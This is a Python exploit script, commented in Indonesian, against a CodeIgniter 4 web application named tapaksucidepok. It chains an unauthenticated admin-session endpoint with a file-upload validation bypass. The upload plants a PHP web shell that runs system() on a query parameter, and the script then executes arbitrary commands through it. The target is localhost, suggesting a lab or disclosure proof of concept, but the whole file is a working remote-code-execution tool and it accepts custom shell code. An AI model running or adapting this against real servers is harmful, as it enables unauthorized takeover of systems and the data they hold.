#!/usr/bin/env python3
"""
exploit.py -- upload file .php ke tapaksucidepok tanpa mengubah kode CMS.

Target : http://localhost/tapaksucidepok  (CodeIgniter 4.6.3, PHP 8.3.36)
Server : PHP built-in server (php -S) + C:/xampps/htdocs/_router.php

RANTAI
  1) GET  /index.php/login/coba
       Login::coba() memanggil simple_login->login('andoyo','andoyo','')
       => sesi admin didapat tanpa kredensial.

  2) POST /index.php/admin/siswa/import        (multipart, field file_excel)
       Admin\\Siswa::import() memvalidasi:
           ext_in[file_excel,xlsx,xls,csv]
       tetapi ekstensi dinilai dari guessExtension() (MIME magic bytes),
       sedangkan nama file disimpan lewat $avatar->getName() (nama dari klien).
       Body diawali "note\\n"  -> finfo = text/plain -> guessExtension() = "csv"
       => lolos ext_in, move() memakai nama klien apa adanya
       => mendarat sebagai assets/upload/file/<nama>.php

  3) GET  /tapaksucidepok/assets/upload/file/<nama>.php?c=<cmd>
       File yang tersimpan diakses langsung sebagai asset statis.

PEMAKAIAN
    python exploit.py -u http://localhost/tapaksucidepok --action mark
    python exploit.py -u http://localhost/tapaksucidepok --action run --cmd "whoami"
"""
import argparse
import http.client
import sys
from urllib.parse import urlsplit

import requests

SHELL_DIR    = "assets/upload/file/"
MARKER       = "upload_wan"


class Exploit:
    def __init__(self, base, timeout=30):
        self.base = base.rstrip("/")
        self.timeout = timeout
        u = urlsplit(self.base)
        self.host = u.hostname
        self.scheme = u.scheme or "http"
        # port default sesuai skema
        self.port = u.port or (443 if self.scheme == "https" else 80)
        self.prefix = u.path.rstrip("/")
        self.s = requests.Session()

    # ------------------------------------------------------------------
    # HTTP mentah (GET) -- tanpa modifikasi ".."
    # ------------------------------------------------------------------
    def raw_get(self, raw_path):
        if self.scheme == "https":
            c = http.client.HTTPSConnection(self.host, self.port,
                                            timeout=self.timeout)
        else:
            c = http.client.HTTPConnection(self.host, self.port,
                                           timeout=self.timeout)
        try:
            c.request("GET", raw_path, headers={
                "Host": self.host,
                "User-Agent": "Mozilla/5.0 (Windows NT 6.1; WOW64; rv:40.0) Gecko/20100101 Firefox/40.0",
                "Connection": "close",
            })
            r = c.getresponse()
            body = r.read()
            hdrs = {k: v for k, v in r.getheaders()}
            return r.status, body, hdrs
        finally:
            c.close()

    # ------------------------------------------------------------------
    # LOGIN / pinjam sesi admin
    # ------------------------------------------------------------------
    def login_borrow(self):
        url = self.base + "/index.php/login/coba"
        print(f"[#] GET  {url}")
        r = self.s.get(url, allow_redirects=False, timeout=self.timeout)
        ck = self.s.cookies.get("ci_session")

        print(f"    HTTP {r.status_code}")
        print(f"    Redirect-Location: {r.headers.get('Location', '(none)')}")
        print(f"    Set-Cookie: ci_session = {ck[:20]}... (len {len(ck) if ck else 0})"
              if ck else "    Set-Cookie: (tidak ada ci_session)")
        print(f"    Response body:")
        for ln in r.text.splitlines()[:6]:
            print(f"       | {ln}")

        if not ck:
            raise RuntimeError(f"login/coba gagal: HTTP {r.status_code}, "
                               f"tanpa ci_session")
        return ck

    # ------------------------------------------------------------------
    # UPLOAD multipart (dengan body yang ditentukan)
    # ------------------------------------------------------------------
    def upload_with_body(self, shell_name, body):
        name = shell_name if shell_name.endswith(".php") \
               else shell_name + ".php"

        url = self.base + "/index.php/admin/siswa/import"
        print(f"[#] POST {url}")
        print(f"    Form-data:")
        print(f"       ID_USER      = 1")
        print(f"       id_rombel    = 1")
        print(f"       import_rombel = (kosong)")
        print(f"    File-field 'file_excel':")
        print(f"       filename     = {name}")
        print(f"       content-type = text/plain")
        print(f"       body      = {body!r}")

        files = {"file_excel": (name, body, "text/plain")}
        data = {"ID_USER": "1", "id_rombel": "1", "import_rombel": ""}
        r = self.s.post(url, files=files, data=data,
                        allow_redirects=False, timeout=self.timeout)

        print(f"    HTTP {r.status_code}")
        print(f"    Redirect-Location: {r.headers.get('Location', '(none)')}")
        print(f"    Response body:")
        for ln in r.text.splitlines()[:8]:
            print(f"       | {ln}")

        return r.status_code, name

    def upload(self, shell_name, code=None):
        name = shell_name if shell_name.endswith(".php") \
               else shell_name + ".php"
        if code is None:
            code = ('<?php echo "' + MARKER + ':"; '
                    'system($_GET["c"]." 2>&1"); ?>')
        body = b"note\n" + code.encode()
        return self.upload_with_body(shell_name, body)

    # ------------------------------------------------------------------
    # Akses file yang diupload
    # ------------------------------------------------------------------
    def shell_path(self, name):
        return f"{self.prefix.rstrip('/')}/{SHELL_DIR}{name}"

    def run_cmd(self, name, cmd="whoami"):
        url = self.shell_path(name) + "?c=" + requests.utils.quote(cmd, safe="")
        st, body, hdrs = self.raw_get(url)
        txt = body.decode("utf-8", "replace")
        print(f"    HTTP {st}")
        print(f"    Content-Type: {hdrs.get('Content-Type', '(none)')}")
        print(f"    Body:")
        for ln in txt.splitlines():
            print(f"       | {ln}")
        return st, txt

    # ------------------------------------------------------------------
    # VERIFY -- hanya cek apakah file ada (bukan eksekusi)
    # ------------------------------------------------------------------
    def verify(self, name):
        url = self.shell_path(name) + "?c=whoami"
        st, body, hdrs = self.raw_get(url)
        txt = body.decode("utf-8", "replace")
        executed = ("<?php" not in txt) and len(txt.strip()) > 0
        print(f"    URL: {url}")
        print(f"    HTTP: {st}")
        print(f"    Content-Type: {hdrs.get('Content-Type', '(none)')}")
        print(f"    Body:")
        for ln in txt.splitlines():
            print(f"       | {ln}")
        return st, txt, executed

    # ------------------------------------------------------------------
    # MARK -- cek eksekusi via marker
    # ------------------------------------------------------------------
    def mark(self, name):
        """True hanya kalau penanda muncul DAN '<?php' tidak ada
        (artinya dieksekusi, bukan disajikan mentah)."""
        url = self.shell_path(name) + "?c=whoami"
        st, body, hdrs = self.raw_get(url)
        txt = body.decode("utf-8", "replace")
        executed = (MARKER in txt) and ("<?php" not in txt)

        print(f"    URL: {url}")
        print(f"    HTTP: {st}")
        print(f"    Content-Type: {hdrs.get('Content-Type', '(none)')}")
        print(f"    Headers:")
        for k, v in hdrs.items():
            print(f"       {k}: {v}")
        print(f"    Body:")
        for ln in txt.splitlines():
            print(f"       | {ln}")

        return st, txt, executed


# ======================================================================
def main():
    ap = argparse.ArgumentParser(
        description="tapaksucidepok CI4 upload -> akses file")
    ap.add_argument("-u", "--url", required=True,
                    help="URL target, mis. http://localhost/tapaksucidepok")
    ap.add_argument("--cmd", default="whoami")
    ap.add_argument("--shell-name", default="up_tpsc")
    ap.add_argument("-s", "--shell", default=None,
                    help="path file shell (mis. -s shell.txt) atau kode PHP langsung")
    ap.add_argument("--shell-code", default=None,
                    help="konten shell .php (kalau tidak, pakai default marker)")
    ap.add_argument("--shell-file", default=None,
                    help="path file .php yang isinya jadi shell (baca mentah)")
    ap.add_argument("--action", choices=["verify", "run", "mark"],
                    default="run")
    a = ap.parse_args()

    e = Exploit(a.url)

    # pilih konten shell
    # -s / --shell : path file ATAU kode PHP langsung
    shell_src = a.shell or a.shell_file
    if shell_src:
        import os
        if os.path.isfile(shell_src):
            with open(shell_src, "rb") as f:
                shell_body = f.read()
            shell_code = shell_body.decode("utf-8", "replace")
            print(f"[i] konten shell dari file {shell_src} ({len(shell_body)} byte)")
        else:
            shell_code = shell_src
            shell_body = shell_code.encode("utf-8")
            print(f"[i] konten shell dari argumen -s ({len(shell_body)} byte)")
        if shell_body.startswith(b"<?php"):
            shell_body = b" " + shell_body
            print(f"    [!] prefix spasi ditambahkan (\"><?php\" -> \" <?php\")")
    elif a.shell_code:
        shell_code = a.shell_code
        shell_body = shell_code.encode("utf-8")
        # kalau belum ada prefix dan langsung <?php, tambahkan spasi
        if shell_body.startswith(b"<?php"):
            shell_body = b" " + shell_body
            print(f"[i] konten shell dari argumen --shell-code ({len(shell_body)} byte)")
            print(f"    [!] prefix spasi ditambahkan (\"<?php\" -> \" <?php\")")
        else:
            print(f"[i] konten shell dari argumen --shell-code ({len(shell_body)} byte)")
    else:
        shell_code = ('<?php echo "' + MARKER + ':"; '
                      'system($_GET["c"]." 2>&1"); ?>')
        shell_body = b" " + shell_code.encode("utf-8")
        print(f"[i] konten shell default (dengan prefix spasi)")

    print("=" * 60)
    print("LANGKAH 1: Login / pinjam sesi admin")
    print("=" * 60)
    try:
        ck = e.login_borrow()
        print(f"[+] sesi didapat: ci_session = {ck[:20]}...\n")
    except Exception as ex:
        print(f"[-] GAGAL: {ex}\n")
        sys.exit(1)

    name = a.shell_name if a.shell_name.endswith(".php") \
           else a.shell_name + ".php"

    print("=" * 60)
    print("LANGKAH 2: Upload file_excel (multipart)")
    print("=" * 60)
    st, name = e.upload_with_body(a.shell_name, shell_body)
    print(f"[+] HTTP {st} -> {name}\n")

    print("=" * 60)
    print("LANGKAH 3: Cek akses file")
    print("=" * 60)
    if a.action == "mark":
        print("[+] mode: mark (cek eksekusi via marker)")
        st, txt, ok = e.mark(name)
        print(f"[+] HTTP {st} | executed = {ok}")
    elif a.action == "verify":
        print("[+] mode: verify (cek keberadaan file)")
        st, txt, ok = e.verify(name)
        print(f"[+] HTTP {st} | ada = {ok}")
    else:  # run
        print("[+] mode: run (jalankan perintah)")
        st, txt = e.run_cmd(name, a.cmd)
        print(f"[+] HTTP {st}")

    print("=" * 60)


if __name__ == "__main__":
    main()
